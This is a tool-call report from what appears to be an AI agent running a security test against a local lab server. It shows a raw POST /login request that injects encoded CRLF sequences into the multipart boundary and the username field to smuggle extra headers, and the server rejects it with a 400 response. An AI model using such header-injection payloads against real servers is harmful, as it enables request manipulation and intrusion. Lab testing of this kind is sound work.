# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-3
- **Call ID**: 3JFpvNVDCEKdqmgM2gfGBZp4ZJf

## Parameters

Parameter generation took **23.39s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "https": "auto",
    "keyword": "X-Boundary-HRS",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  }
}

<|TOOL_PARAM_packet_tIIzO|>
POST /login HTTP/1.1
Host: 127.0.0.1:32852
Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: */*

------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="username"

test%0d%0aX-Body-HRS: proof
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="password"

test
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--
<|TOOL_PARAM_packet_END_tIIzO|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: X-Boundary-HRS
method: GET
packet: |-
    POST /login HTTP/1.1
    Host: 127.0.0.1:32852
    Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Accept: */*

    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    Content-Disposition: form-data; name="username"

    test%0d%0aX-Body-HRS: proof
    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    Content-Disposition: form-data; name="password"

    test
    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32852/login (https=false)
[info] request packet (609 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:32852
Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: */*
Content-Length: 298

------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="username"

test%0d%0aX-Body-HRS: proof
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="password"

test
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--

[info] remote 127.0.0.1:32852 is open
[info] dns: 92ns, connect: 175.503µs, server: 51.202274ms, total: 52.560066ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] request packet [size:609] saved to /home/djx/yakit-projects/temp/http-request-3099609377.txt
[info] response packet [size:525] saved to /home/djx/yakit-projects/temp/http-response-433938831.txt
[info] response packet (525 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:35:31 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:35:31 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

[info] searching keyword pattern: X-Boundary-HRS
``````````

## STDERR

(empty)
